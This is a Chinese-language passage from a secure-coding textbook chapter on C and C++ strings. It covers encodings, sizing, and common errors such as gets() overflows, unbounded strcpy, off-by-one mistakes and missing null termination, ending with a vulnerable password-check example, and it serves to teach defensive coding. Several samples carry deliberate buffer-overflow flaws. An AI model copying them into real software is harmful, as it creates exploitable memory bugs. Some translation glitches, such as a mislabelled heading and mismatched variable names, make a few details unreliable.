数组的一个问题是确定元素的数量。在以下示例中，函数`clear()`使用惯用法`sizeof(array) / sizeof(array[0])`来确定数组中的元素数量。但是，`array`是指针类型，因为它是一个参数。因此，`sizeof(array)`等于`sizeof(int *)`。例如，在架构（如x86-32）上，其中`sizeof(int) == 4`且`sizeof(int *) == 4`，表达式`sizeof(array) / sizeof(array[0])`的结果为1，无论传递的数组长度如何，都不会影响数组的其余部分。

点击此处查看代码图片

```
01 void clear(int array[]) {
02 for (size_t i = 0; i < sizeof(array) / sizeof(array[0]); ++i) {
03 array[i] = 0;
04 }
05 }
06
07 void dowork(void) {
08 int dis[12];
09
10 clear(dis);
11 /* ... */
12 }
```

这是因为当`sizeof`运算符应用于声明为数组或函数类型的参数时，它会产生调整后的（指针）类型的大小。`strlen()`函数可用于确定正确以空字符结尾的字符串的长度，但不能确定数组中可用的空间。CERT C安全编码标准[Seacord 2008]包含“ARR01-C. 在获取数组大小时，不要对指针应用`sizeof`运算符”，警告不要出现此问题。

字符串中的字符属于执行环境中解释的字符集——执行字符集。这些字符由C标准定义的基本字符集和零个或多个扩展字符组成，扩展字符不是基本字符集的成员。执行字符集成员的值由实现定义，但例如可能是7位美国ASCII字符集的值。

C使用*区域设置*的概念，可以通过`setlocale()`函数更改，以跟踪实现支持的各种约定，例如语言和标点符号。当前区域设置确定哪些字符可用作扩展字符。

基本执行字符集包括拉丁字母表的26个大写字母和26个小写字母、10个十进制数字、29个图形字符、空格字符以及表示水平制表符、垂直制表符、换页符、警报、退格、回车和换行的控制字符。基本字符集中每个成员的表示都适合一个字节。一个所有位都设置为0的字节，称为*空字符*，必须存在于基本执行字符集中；它用于终止字符串。

执行字符集可能包含大量字符，因此可能需要多个字节来表示扩展字符集中的某些单个字符。这称为*多字节字符集*。在这种情况下，基本字符必须仍然存在，基本字符集中的每个字符都编码为一个字节。任何其他字符的存在、含义和表示都特定于区域设置。字符串有时可能被称为*多字节字符串*，以强调它可能包含多字节字符。这些与每个字符长度相同的宽字符串不同。

多字节字符集可能具有*状态依赖编码*，其中每个多字节字符序列始于*初始移位状态*，并在序列中遇到特定多字节字符时进入其他*区域设置特定移位状态*。在初始移位状态下，所有单字节字符都保留其通常的解释且不改变移位状态。序列中后续字节的解释是当前移位状态的函数。

## UTF-8

UTF-8是一种多字节字符集，可以表示Unicode字符集中的每个字符，但也与7位美国ASCII字符集向后兼容。每个UTF-8字符由1到4个字节表示（参见表2.1）。如果字符仅由1个字节编码，则高位为0，其他位给出代码值（范围0到127）。如果字符由超过1个字节的序列编码，则第一个字节具有与序列中字节总数相同数量的前导1位，后跟一个0位，后续字节均由前导10位模式标记。字节序列中的其余位被串联以形成Unicode代码点值（范围0x80到0x10FFFF）。因此，前导位为0的字节是单字节代码，具有多个前导1位的字节是多字节序列的第一个，具有前导10位模式的字节是多字节序列的延续字节。字节的格式允许在不从字符串开头解码的情况下检测每个序列的开头。

表2.1. 格式正确的UTF-8字节序列

| 代码点 | 第一个字节 | 第二个字节 | 第三个字节 | 第四个字节 |
| :--- | :--- | :--- | :--- | :--- |
| U+0000..U+007F | 00..7F | | | |
| U+0080..U+07FF | C2..DF | 80..BF | | |
| U+0800..U+0FFF | E0 | A0..BF | 80..BF | |
| U+1000..U+CFFF | E1..EC | 80..BF | 80..BF | |
| U+D000..U+D7FF | ED | 80..9F | 80..BF | |
| U+E000..U+FFFF | EE..EF | 80..BF | 80..BF | |
| U+10000..U+3FFFF | F0 | 90..BF | 80..BF | 80..BF |
| U+40000..U+FFFFF | F1..F3 | 80..BF | 80..BF | 80..BF |
| U+100000..U+10FFFF | F4 | 80..BF | 80..BF | 80..BF |

来源：[Unicode 2012]

前128个字符构成基本执行字符集；这些字符中的每一个都适合一个字节。

UTF-8解码器有时是安全漏洞。在某些情况下，攻击者可以通过发送UTF-8语法不允许的八位字节序列来利用不谨慎的UTF-8解码器。*CERT C安全编码标准*[Seacord 2008]包含“MSC10-C. 字符编码—UTF-8相关问题”，描述了此问题和其他UTF-8相关问题。

## 宽字符串

为了处理大字符集中的字符，程序可以将每个字符表示为宽字符，宽字符通常比普通字符占用更多空间。大多数实现选择16位或32位来表示宽字符。宽字符串大小调整的问题在“调整字符串大小”部分中介绍。

宽字符串是以第一个空宽字符结尾并包含该字符的连续宽字符序列。指向宽字符串的指针指向其初始（最低地址）宽字符。宽字符串的长度是空宽字符之前的宽字符数量，宽字符串的值是包含的宽字符的代码值序列，按顺序排列。

## 字符串字面量

字符串字面量是用双引号括起来的零个或多个字符的序列，例如"xyz"。宽字符串字面量相同，但前缀为字母L，例如L"xyz"。

在字符常量或字符串字面量中，执行期间使用的字符集的成员由源代码中的相应成员或由反斜杠\后跟一个或多个字符组成的转义序列表示。一个所有位都设置为0的字节，称为空字符，必须存在于基本执行字符集中；它用于终止字符串。

在编译期间，由任何相邻字符序列和相同前缀的字符串字面量标记指定的多字节字符序列被串联成一个单一的多字节字符序列。如果任何标记具有编码前缀，则生成的多字节字符序列被视为具有相同的前缀；否则，它被视为字符串字面量。不同前缀的宽字符串字面量标记是否可以串联（以及如果可以，生成的多字节字符序列的处理方式）由实现定义。例如，以下每个相邻字符串字面量标记序列

```
"a" "b" L"c"
```





```
"a" "b" "c"
L"a" L"b" L"c"
is equivalent to the string literal
L"abc"
```

接下来，一个值为 0 的字节或代码会被追加到由字符串字面量或字面量产生的每个字符序列末尾。（字符串字面量不一定是字符串，因为可以通过 \0 转义序列在其中嵌入空字符。）然后，该字符序列用于初始化一个具有静态存储期且长度刚好足以容纳该序列的数组。对于字符串字面量，数组元素的类型为 char，并用字符序列的各个字节进行初始化。对于宽字符串字面量，数组元素的类型为 wchar_t，并用与字符序列对应的宽字符序列进行初始化，该序列由 mbstowcs()（多字节字符串到宽字符字符串函数，使用实现定义的当前区域设置）定义。包含执行字符集中未表示的字符或转义序列的字符串字面量的值是实现定义的。

在 C 中，字符串字面量的类型是 char 数组，但在 C++ 中是 const char 数组。因此，在 C 中字符串字面量是可修改的。但是，如果程序尝试修改这样的数组，行为是未定义的——因此，The CERT C Secure Coding Standard [Seacord 2008] 中的 "STR30-C. 不要尝试修改字符串字面量。" 禁止这种行为。这条规则的一个原因是，C 标准没有规定这些数组必须是不同的，只要它们的元素具有适当的值即可。例如，编译器有时会将多个相同的字符串字面量存储在同一地址，因此修改其中一个字面量可能会导致其他字面量也随之改变。这条规则的另一个原因是，字符串字面量经常存储在只读内存（ROM）中。

C 标准允许数组变量同时声明带边界和初始化字面量。初始化字面量也隐含了指定元素数量的数组大小。对于字符串，字符串字面量指定的大小是字面量中的字符数加上一个用于终止空字符的字符。

数组变量通常由字符串字面量初始化，并声明一个与字符串字面量中的字符数匹配的显式边界。例如，以下声明使用一个字符串字面量来初始化字符数组，该字面量定义的字符数比数组能容纳的多一个（包括终止 '\0'）：

```
const char s[3] = "abc";
```

数组 s 的大小是 3，尽管字符串字面量的大小是 4；因此，尾随空字节被省略。随后将数组作为以空字符终止的字节字符串使用可能会导致漏洞，因为 s 没有正确以空字符终止。

更好的方法是不指定由字符串字面量初始化的字符串的边界，因为编译器会自动为整个字符串字面量（包括终止空字符）分配足够的空间：

```
const char s[] = "abc";
```

这种方法还简化了维护，因为即使字符串字面量的大小发生变化，也始终可以推导出数组的大小。The CERT C Secure Coding Standard [Seacord 2008] 中的 "STR36-C. 不要指定由字符串字面量初始化的字符数组的边界。" 进一步描述了此问题。

## C++ 中的字符串

多字节字符串和宽字符串都是 C++ 程序中常见的数据类型，但也有许多尝试创建字符串类。大多数 C++ 开发者至少编写过一个字符串类，并且存在许多广泛接受的形式。C++ 的标准化 [ISO/IEC 1998] 促进了标准类模板 std::basic_string。basic_string 模板表示一个字符序列。它支持序列操作以及搜索和连接等字符串操作，并按字符类型参数化：

- string 是类模板特化 basic_string<char> 的 typedef。
- wstring 是类模板特化 basic_string<wchar_t> 的 typedef。

因为 C++ 标准定义了其他字符串类型，C++ 还为多字节字符串定义了其他术语。以空字符终止的字节字符串（NTBS）是一个字符序列，其最高寻址的具有定义内容的元素的值为 0（终止空字符）；序列中没有其他元素的值为 0。以空字符终止的多字节字符串（NTMBS）是一个 NTBS，它构成一个有效多字节字符序列，起始和结束于初始移位状态。

basic_string 类模板特化比以空字符终止的字节字符串更不容易出错和产生安全漏洞。不幸的是，C++ 字符串对象与以空字符终止的字节字符串之间存在不匹配。具体来说，大多数 C++ 字符串对象被视为原子实体（通常按值或引用传递），而现有库函数接受指向以空字符终止的字符序列的指针。在标准 C++ 字符串类中，内部表示不必以空字符终止 [Stroustrup 1997]，尽管所有常见实现都是以空字符终止的。其他一些字符串类型，例如 Win32 LSA_UNICODE_STRING，也不必以空字符终止。因此，访问字符串内容、确定字符串长度以及确定字符串是否为空的方式有所不同。

在 C++ 程序中几乎不可能避免使用多种字符串类型。如果你想专门使用 basic_string，必须确保不存在

- basic_string 字面量。诸如 "abc" 之类的字符串字面量是静态以空字符终止的字节字符串。
- 与接受以空字符终止的字节字符串的现有库进行交互（例如，<cstring> 中声明的函数签名操作的许多对象都是 NTBS）。
- 与接受以空字符终止的宽字符字符串的现有库进行交互（例如，<cwchar> 中声明的函数签名操作的许多对象都是宽字符序列）。

通常，C++ 程序使用以空字符终止的字节字符串和一个字符串类，尽管在旧代码库中通常需要处理多个字符串类 [Wilson 2003]。

## 字符类型

char、signed char 和 unsigned char 这三种类型统称为字符类型。编译器有权将 char 定义为与 signed char 或 unsigned char 具有相同范围、表示和行为。无论做出何种选择，char 都是一种不同的类型。

虽然没有在一个地方说明，但 C 标准在选择字符类型时遵循一致的哲学：

### signed char 和 unsigned char

- 适用于小整数值

### 普通 char

- 字符串字面量中每个元素的类型
- 用于字符数据（有符号性意义不大），而非整数数据

以下程序片段展示了标准字符串处理函数 strlen() 分别与普通字符字符串、有符号字符字符串和无符号字符字符串一起被调用。strlen() 函数接受一个类型为 const char * 的单个参数。

单击此处查看图像

```
1 size_t len;
2 char *cstr = "char string";
3 signed char scstr = "signed char string";
4 unsigned char ucstr[] = "unsigned char string";
5
6 len = strlen(cstr);
7 len = strlen(scstr); /* warns when char is unsigned */
8 len = strlen(ucstr); /* warns when char is signed */
```

按高警告级别编译并符合“MSC00-C. 在高警告级别下干净编译”时，会在以下情况发出警告：

- 当 char 为有符号时，从 unsigned char[] 转换为 const char *
- 当 char 为无符号时，从 signed char[] 转换为 const char *

需要强制类型转换来消除这些警告，但过多的强制类型转换会使代码难以阅读并隐藏合法的警告消息。

如果使用 C++ 编译器编译此代码，则从 unsigned char[] 到 const char * 以及从 signed char[] 到 const char * 的转换将被标记为需要强制类型转换的错误。“STR04-C. 对基本字符集中的字符使用 plain char”建议使用 plain char 以与标准窄字符串处理函数兼容。

## int 类型

int 类型用于可能是 EOF（负值）或字符数据的数据，后者被解释为 unsigned char 以防止符号扩展，然后转换为 int。例如，在 int 类型表示为 32 位值的平台上，扩展 ASCII 代码 0xFF 将被返回为 00 00 00 FF。

- 因此，fgetc()、getc()、getchar()、fgetwc() 和 getwchar() 返回 int。
- <ctype.h> 中声明的字符分类函数（例如 isalpha()）接受 int，因为它们可能会接收 fgetc() 或列表中其他函数的结果。





在 C 语言中，字符常量的类型为 int。其值为普通 char 转换为 int 后的值。也许令人惊讶的后果是，对于所有字符常量 c，sizeof c 等于 sizeof int。这也意味着，例如，当 x 是类型 char 的变量时，sizeof 'a' 不等于 sizeof x。

在 C++ 中，仅包含一个字符的字符量的类型为 char，因此，与 C 不同，其大小为 1。在 C 和 C++ 中，宽字符量的类型为 wchar_t，多字符量的类型为 int。

### unsigned char

unsigned char 类型在被操作的对象可能为任何类型，并且需要访问该对象的所有位时很有用，例如与 write() 配合使用。与其他整数类型不同，unsigned char 具有独特的属性，即存储在类型为 unsigned char 的对象中的值保证使用纯二进制表示法表示。纯二进制表示法由 C 标准定义为“一种用于整数的位置表示法，使用二进制数字 0 和 1，其中连续位所表示的值是累加的，从 1 开始，并乘以连续的 2 的整数幂，除了可能位于最高位的位之外。”

类型为 unsigned char 的对象保证没有填充位，因此也没有陷阱表示。结果是，任何类型的非位字段对象都可以复制到 unsigned char 数组中（例如，通过 memcpy()），并按 1 字节逐个检查其表示。

### wchar_t

- 宽字符用于自然语言字符数据。

“STRCO-0. 使用适当类型表示字符”建议字符类型的使用遵循相同的哲学。对于基本字符集中的字符，所使用的数据类型无关紧要，类型兼容性除外。

### 调整字符串大小

正确调整字符串大小对于防止缓冲区溢出和其他运行时错误至关重要。字符串大小不正确可能导致缓冲区溢出，例如，在分配大小不足的缓冲区时。CERT C 安全编码标准 [Seacord 2008]，“STR31-C. 保证字符串存储有足够的空间容纳字符数据和空终止符”，解决了这个问题。数组和字符串的几个重要属性对于正确分配空间和防止缓冲区溢出至关重要：

- **大小**：分配给数组的字节数（与 sizeof(array) 相同）。
- **计数**：数组中的元素数量（与 Visual Studio 2010 的 _countof(array) 相同）。
- **长度**：空终止符之前的字符数量。

混淆这些概念经常会导致 C 和 C++ 程序中的严重错误。C 标准保证类型为 char 的对象由单个字节组成。因此，char 数组的大小等于 char 数组的计数，这也是边界。长度是空终止符之前的字符数量。对于正确空终止的类型为 char 的字符串，长度必须小于或等于大小减 1。

当宽字符字符串被误认为是窄字符串或多字节字符字符串时，可能会调整不当的大小。C 标准将 wchar_t 定义为一种整数类型，其值范围可以表示受支持的区域设置中指定的最大扩展字符集的所有成员的不同代码。Windows 使用 UTF-16 字符编码，因此 wchar_t 的大小通常为 2 字节。Linux 和 OS X（GCC/g++ 和 Xcode）使用 UTF-32 字符编码，因此 wchar_t 的大小通常为 4 字节。在大多数平台上，wchar_t 的大小至少为 2 字节，因此，wchar_t 数组的大小不再等于同一数组的计数。试图否则的程序可能包含错误。例如，在以下程序片段中，strlen() 函数被错误地用于确定宽字符字符串的大小：

单击此处查看代码图像

```
1 wchar_t *wide_str1 = L"0123456789";
2 wchar_t *wide_str2 = (wchar_t *)malloc(strlen(wide_str1) + 1);
3 if (wide_str2 == NULL) {
4 /* handle error */
5 }
6 /* ... */
7 free(wide_str2);
8 wide_str2 = NULL;
```

编译此程序时，Microsoft Visual Studio 2012 会生成不兼容类型警告并终止翻译。GCC 4.7.2 也会生成不兼容类型警告，但继续编译。

strlen() 函数计算空终止字节字符串中终止空字节之前的字符数量（长度）。但是，宽字符可以包含空字节，特别是当它们来自 ASCII 字符集时，如本示例所示。结果，strlen() 函数将返回字符串中第一个空字节之前的字节数。

在以下程序片段中，wcslen() 函数被正确地用于确定宽字符字符串的大小，但长度没有乘以 sizeof(wchar_t)：

单击此处查看代码图像

```
1 wchar_t *wide_str1 = L"0123456789";
2 wchar_t *wide_str3 = (wchar_t *)malloc(wcslen(wide_str1) + 1);
3 if (wide_str3 == NULL) {
4 /* handle error */
5 }
6 /* ... */
7 free(wide_str3);
8 wide_str3 = NULL;
```

以下程序片段正确计算包含宽字符串副本所需的字节数（包括终止字符）：

单击此处查看代码图像

```
01 wchar_t *wide_str1 = L"0123456789";
02 wchar_t *wide_str2 = (wchar_t *)malloc(
03 (wcslen(wide_str1) + 1) * sizeof(wchar_t)
04 );
05 if (wide_str2 == NULL) {
06 /* handle error */
07 }
08 /* ... */
09 free(wide_str2);
10 wide_str2 = NULL;
```

CERT C 安全编码标准 [Seacord 2008]，“STR31-C. 保证字符串存储有足够的空间容纳字符数据和空终止符”，正确地提供了关于调整宽字符串大小的其他信息。

### 2.2. 常见字符串操作错误

在 C 或 C++ 中操作字符串容易出错。四种常见错误是无界字符串复制、离之一错误、空终止错误和字符串截断。

### 边界不当的字符串复制

当数据从源复制到固定长度字符数组时（例如，从标准输入读取到固定长度缓冲区时），就会发生边界不当的字符串复制。示例 2.1 显示了 ISO/IEC TR 24731-2 附录 A 中的一个程序，该程序使用 gets() 函数从标准输入读取字符到固定长度字符数组，直到读取到换行符或遇到文件结束（EOF）条件。

### 示例 2.1. 从 stdin() 读取

单击此处查看代码图像

```
01 #include <stdio.h>
02 #include <stdlib.h>
03
04 void get_y_or_n(void) {
05 char response[8];
06 puts("Continue? [y: n: ");
07 gets(response);
08 if (response[0] == 'n')
09 exit(0);
10 return;
```

此示例仅使用 C99 中存在的接口，尽管 gets() 函数在 C99 中已弃用并在 C11 中被删除。CERT C 安全编码标准 [Seacord 2008]，“MSC34-C. 不要使用已弃用或过时的函数”，禁止使用此函数。

该程序在 Microsoft Visual C++ 2010 下编译和运行，但会在警告级别 /W3 下警告使用 gets()。使用 G++ 4.6.1 编译时，编译器会警告 gets()，但除此之外编译干净。

如果在提示符处输入超过八个字符（包括空终止符），该程序将具有未定义行为。

gets() 函数的主要问题是它没有提供指定要读取的字符数限制的方法。

此限制在该函数的以下符合实现中很明显：

单击此处查看代码图像

```
01 char *gets(char *dest) {
02   int c = getchar();
03   char *p = dest;
04   while (c != EOF && c != '\n') {
05     *p++ = c;
06     c = getchar();
07   }
08   *p = '\0';
09   return dest;
10 }
```

从无界源（例如 stdin()）读取数据为程序员创造了一个有趣的问题。因为无法事先知道用户会提供多少个字符，所以无法预分配足够长度的数组。一种常见的解决方案是静态分配一个被认为远大于所需长度的数组。在此示例中，程序员期望用户只输入一个字符，因此假设八个字符的数组长度不会被超过。对于友好的用户，这种方法效果很好。但对于恶意用户，固定长度字符数组很容易被超过，导致未定义行为。CERT C 安全编码标准 [Seacord 2008]，“STR35-C. 不要从无界源向固定长度数组复制数据”，禁止这种方法。

### 复制和连接字符串

复制和连接字符串时容易出错，因为执行此功能的许多标准库调用（例如 strcpy()、strcat() 和 sprintf()）执行无界复制操作。

从命令行读取的参数存储在进程内存中。当程序接受命令行参数时，程序启动时调用的函数 main() 通常声明如下：

单击此处查看代码图像

```
1 int main(int argc, char *argv[]) {
2   /* ...*/
3 }
```

命令行参数作为指向数组成员 argv[0] 到 argv[argc-1] 中空终止字符串的指针传递给 main()。如果 argc 的值大于 0，则按惯例，argv[0] 指向的字符串是程序名。如果 argc 的值大于 1，则 argv[1] 到 argv[argc-1] 引用的字符串是实际程序参数。在任何情况下，argv[argc] 都保证为 NULL。

当为复制程序输入（例如命令行参数）分配的空间不足时，可能会发生漏洞。尽管 argv[0] 按惯例包含程序名，但攻击者可以通过提供超过 128 字节的字符串来控制 argv[0] 的内容，从而在以下程序中造成漏洞。此外，攻击者可以将 argv[0] 设置为 NULL 来调用此程序：

单击此处查看代码图像

```
1 int main(int argc, char *argv[]) {
2   /* ... */
3   char prog_name[128];
4   strcpy(prog_name, argv[0]);
5   /* ... */
6 }
```

该程序在 Microsoft Visual C++ 2012 下编译和运行，但会在警告级别 /W3 下警告使用 strcpy()。该程序也在 G++ 4.7.2 下编译和运行。如果定义了 _FORTIFY_SOURCE，则如果 strcpy() 的调用导致缓冲区溢出，程序会因对象大小检查而在运行时中止。

strlen() 函数可用于确定 argv[0] 到 argv[argc-1] 引用的字符串的长度，以便


可以动态分配足够的内存。请记住添加一个字节以容纳终止字符串的空字符。请注意，必须小心避免假设 argv 数组的任何元素（包括 argv[0]）都是非空的。

单击此处查看代码图像

```
01 int main(int argc, char *argv[]) {
02    /* Do not assume that argv[0] cannot be null */
03    const char * const name = argv[0] ? argv[0] : "";
04    char *prog_name = (char *)malloc(strlen(name) + 1);
05    if (prog_name != NULL) {
06       strcpy(prog_name, name);
07    }
08    else {
09       /* Failed to allocate memory - recover */
10    }
11    /* ... */
12 }
```

使用 strcpy() 函数是完全安全的，因为目标数组的大小已适当设置。仍然可能希望将 strcpy() 函数替换为对“更安全”函数的调用，以消除编译器或分析工具生成的诊断消息。

POSIX strdup() 函数也可用于复制字符串。strdup() 函数接受指向字符串的指针，并返回指向新分配的重复字符串的指针。可以通过将返回的指针传递给 free() 来回收此内存。strdup() 函数在 ISO/IEC TR 24731-2 [ISO/IEC TR 24731-2:2010] 中定义，但未包含在 C99 或 C11 标准中。

## strncpy() 函数

另一个常用于复制字符串的标准库函数是 sprintf() 函数。sprintf() 函数在格式字符串的控制下将输出写入数组。在写入的字符末尾会写入一个空字符。由于 sprintf() 指定了根据格式字符串转换后续参数的方式，因此往往难以确定目标数组所需的最大大小。例如，在常见的 ILP32 和 LP64 平台上（INT_MAX = 2,147,483,647），表示 int 类型参数值作为字符串最多可能需要 11 个字符（不输出逗号，且可能有负号）。浮点值更难以预测。

snprintf() 函数增加了一个额外的 size_t 参数 n。如果 n 为 0，则不写入任何内容，且目标数组可能是空指针。否则，超出第 n–1 个字符的输出字符会被丢弃，而不是写入数组，并且在实际写入数组的字符末尾会写入一个空字符。snprintf() 函数返回如果 n 足够大本应写入的字符数（不包括终止空字符），如果发生编码错误则返回负值。因此，空终止输出完全写入的当且仅当返回值非负且小于 n。snprintf() 函数是一个相对安全的函数，但与其他格式化输出函数一样，它也容易受到格式字符串漏洞的影响。需要检查 snprintf() 返回的值，因为该函数可能会失败，不仅是因为缓冲区空间不足，还可能是因为其他原因，例如函数执行期间的内存不足情况。有关更多信息，请参见 The CERT C Secure Coding Standard [Seacord 2008]、“FIO04-C. 检测并处理输入和输出错误”和“FIO03-C. 检测并处理导致未定义行为的输入输出错误”。

无界字符串复制不仅限于 C 编程语言。例如，如果用户向以下 C++ 程序输入超过 11 个字符，将导致越界写入：

单击此处查看代码图像

```
1 #include <iostream>
2
3 int main(void) {
4    char buf[12];
5
6    std::cin >> buf;
7    std::cout << "echo: " << buf << '\n';
8 }
```

该程序在 Microsoft Visual C++ 2012 的警告级别 /W4 下可以干净编译。它也可以在 G++ 4.7.2 的选项 -Wall -Wextra -pedantic 下干净编译。

标准对象 std::cin 的类型是 std::istream 类。istream 类实际上是字符类型 char 上的 std::basic_istream 类模板的特化，它提供成员函数以协助从流缓冲区读取和解释输入。所有格式化输入都使用提取运算符 operator>> 执行，C++ 定义了 operator>> 的成员和非成员重载，包括该运算符提取字符并将其存储在 str 指向的数组的连续元素中。当下一个元素是有效空白字符、空字符或到达 EOF 时，提取结束。如果将字段宽度（可以使用 ios_base::width 或 setw() 设置）设置为大于 0 的值，则可以将提取操作限制为一定数量的字符（从而避免缓冲区溢出的可能性）。在这种情况下，提取在提取的字符数达到字段宽度值之前一个字符结束，为结束空字符留出空间。在调用此提取操作后，字段宽度的值会自动重置为 0。在提取的字符后会自动追加一个空字符。

如果将继承的字段宽度成员（ios_base::width）设置为大于 0 的值，则可以将提取操作限制为指定数量的字符（从而避免越界写入的可能性）。在这种情况下，提取在提取的字符数达到字段宽度值之前一个字符结束，为结束空字符留出空间。在调用此提取操作后，字段宽度的值会重置为 0。

示例 2.2 中的程序通过将字段宽度成员设置为字符数组 buf 的大小，消除了前一个示例中的溢出。该示例表明，C++ 提取运算符不存在与 C 函数 gets() 相同的固有缺陷。

## 示例 2.2. 字段宽度成员

单击此处查看代码图像

```
1 #include <iostream>
2
3 int main(void) {
4   char buf[12];
5
6   std::cin.width(12);
7   std::cin >> buf;
8   std::cout << "echo: " << buf << '\n';
9 }
```

## 差一错误

差一错误是与空终止字符串相关的另一个常见问题。差一错误与无界字符串复制类似，因为两者都涉及在数组边界之外写入。以下程序在 Microsoft Visual C++ 2010 的 /W4 下可以干净编译和链接，并在 Windows 7 上无错误运行，但包含多个差一错误。你能找出该程序中的所有差一错误吗？

单击此处查看代码图像

```
01 #include <string.h>
02 #include <stdio.h>
03
04 #include <stdlib.h>
05
06 int main(void) {
07   char s1[] = "012345678";
08   char s2[] = "0123456789";
09   char *dest;
10   int i;
11
12   strcpy_s(s1, sizeof(s2), s2);
13   dest = (char *)malloc(strlen(s1));
14   for (i=1; i <= 11; i++)
15     dest[i] = s1[i];
16
17   dest[i] = '\0';
18   printf("dest = %s", dest);
19   /* ... */
20 }
```

其中许多错误是新手错误，但有经验的程序员有时也会犯。开发和部署类似于此的程序很容易，这些程序在大多数系统上可以编译和运行而无错误。

## 空终止错误

字符串的另一个常见问题是未能正确地将其空终止。如果数组中最后一个元素处或之前存在空终止符，则字符串已正确空终止。如果字符串缺少终止空字符，程序可能会被诱导在数组边界之外读取或写入数据。

在将字符串安全地作为参数传递给标准字符串处理函数（如 `strcpy()` 或 `strlen()`）之前，字符串必须在数组最后一个元素的地址处或之前包含空终止字符。空终止字符是必要的，因为这些函数以及 C 标准定义的其他字符串处理函数，都依赖其存在来标记字符串的结束。同样，在程序遍历字符数组之前，字符串必须已空终止，此时循环的终止条件取决于字符串所分配内存中是否存在空终止字符：

![](img/306ff08bf9633cc820247ee762b7c9da_44_0.png)

```
1 size_t i;
2 char ntb[16];
3 /* ... */
4 for (i = 0; i < sizeof(ntb); ++i) {
5 if (ntbs[i] == '\0') break;
6 /* ... */
7 }
```

以下程序在 Microsoft Visual C++ 2010 下可以编译，但在警告级别 /W3 下会警告使用 `strncpy()` 和 `strcpy()`。当 Linux 上的 GCC 将 `_FORTIFY_SOURCE` 宏定义为非零值时，也会在运行时诊断该问题。

![](img/306ff08bf9633cc820247ee762b7c9da_44_1.png)

```
1 int main(void) {
2 char a[16];
3 char b[16];
4 char c[16];
5 strncpy(a, "0123456789abcdef", sizeof(a));
6 strncpy(b, "0123456789abcdef", sizeof(b));
7 strcpy(c, a);
8 /* ... */
9 }
```

在此程序中，三个字符数组 a[]、b[] 和 c[] 均声明为 16 字节。尽管对 a 的 `strncpy()` 限制为写入 `sizeof(a)`（16 字节），但由于 `strncpy()` 函数的历史和标准行为，生成的字符串未空终止。

根据 C 标准，`strncpy()` 函数从源数组向目标数组复制不超过 n 个字符（空字符之后的字符不复制）。因此，如果源数组的前 n 个字符中没有空字符（如本示例所示），则结果不会空终止。

对 b 的 `strncpy()` 也有类似结果。取决于编译器如何分配存储，a[] 之后的存储可能巧合地包含一个空字符，但这由编译器未指定，在本示例中不太可能，特别是当存储紧密排列时。结果是，对 c 的 `strcpy()` 可能会远远超出数组边界进行写入，因为存储在 a[] 中的字符串未正确空终止。

CERT C 安全编码标准 [Seacord 2008] 包含 "STR32-C. 按要求空终止字节字符串。" 请注意，该规则并不排除使用字节数组。例如，以下程序片段没有问题，即使在调用 `strncpy()` 后存储在 `ntbs` 字符数组中的字符串可能未正确空终止：

![](img/306ff08bf9633cc820247ee762b7c9da_44_2.png)

```
1 char ntb[NTBS_SIZE];
2
3 strncpy(ntbs, source, sizeof(ntbs)-1);
4 ntbs[sizeof(ntbs)-1] = '\0';
```

空终止错误（如本节中描述的其他字符串错误）难以检测，并可能在已部署的代码中潜伏，直到特定输入集导致故障。代码不能依赖于编译器如何分配内存，这可能会从一个编译器版本更改为下一个版本。

## 字符串截断

当目标字符数组不足以容纳字符串内容时，可能会发生字符串截断。字符串截断可能发生在程序读取用户输入或复制字符串时，通常是程序员试图防止缓冲区溢出的结果。虽然不如缓冲区溢出严重，但字符串截断会导致数据丢失，在某些情况下可能导致软件漏洞。

## 无函数的字符串错误



标准字符串处理库 <string.h> 中定义的大多数函数，包括 strcpy()、strcat()、strcpy()、strcat() 和 strtok()，都容易出错。例如，Microsoft Visual Studio 因此已弃用其中许多函数。

然而，由于以空字符结尾的字节字符串是作为字符数组实现的，即使不调用任何函数，也可能执行不安全的字符串操作。以下程序包含由字符串复制操作导致的缺陷，但并未调用任何字符串库函数：

单击此处查看代码图像

```
01 int main(int argc, char *argv[]) {
02   int i = 0;
03   char buff[128];
04   char *arg = argv[1];
05   if (argc == 0) {
06     puts("No arguments");
07     return EXIT_FAILURE;
08   }
09   while (arg[i] != '\0') {
10     buff[i] = arg[i];
11     i++;
12   }
13   buff[i] = '\0';
14   printf("buff = %s\n", buff);
15   exit(EXIT_SUCCESS);
16 }
```

该有缺陷的程序接受一个字符串参数，将其复制到 buff 字符数组，并打印缓冲区的内容。变量 buff 被声明为一个固定的 128 字符数组。如果传递给程序的第一个参数等于或超过 128 个字符（请记住尾随空字符），则程序会写入固定大小数组边界之外。

显然，消除危险函数的使用并不能保证您的程序没有安全缺陷。在以下部分中，您将看到这些安全缺陷如何导致可利用的漏洞。

### 2.3. 字符串漏洞与利用

前几节描述了在 C 或 C++ 中操作字符串时的常见错误。当代码对来自命令行参数、环境变量、控制台输入、文本文件和网络连接等外部来源的不可信数据进行操作时，这些错误就会变得危险。取决于程序的使用和部署方式，外部数据可能是可信的，也可能是不可信的。然而，往往很难预测软件可能的所有使用方式。开发期间做出的假设在代码部署后往往不再有效。假设的改变是漏洞的常见来源。因此，将所有外部数据视为不可信数据更为安全。

在软件安全分析中，如果一个值来自不可信来源（程序控制之外）且未经过清理以确保其符合值消费者要求的任何值约束（例如，所有字符串都以空字符结尾），则该值被认为是被污染的。

### 被污染的数据

示例 2.3 是一个简单的程序，用于检查用户密码（应被视为被污染的数据）并授予或拒绝访问权限。

### 示例 2.3. IsPasswordOK 程序

单击此处查看代码图像

```
01 bool IsPasswordOK(void) {
02   char Password[12];
03
04   gets(Password);
05   return 0 == strcmp(Password, "goodpass");
06 }
07
08 int main(void) {
09   bool FwStatus;
10
11   puts("Enter password:");
12   FwStatus = IsPasswordOK();
13   if (FwStatus == false) {
14     puts("Access denied");
15     exit(-1);
16     }
17 }
```

该程序展示了字符串可能被滥用的方式，并非密码检查的典范。IsPasswordOK 程序从 main() 函数开始。首先执行的行是 puts() 调用，用于打印字符串字面量。puts() 函数由 C 标准定义为字符输出函数，在 <stdio.h> 中声明，并将字符串写入由 stdout 指向的输出流，后跟一个换行字符 ('\n')。调用 IsPasswordOK() 函数从用户处获取密码。该函数返回一个布尔值：如果密码有效则为 true，否则为 false。会测试 FwStatus 的值，并允许或拒绝访问。

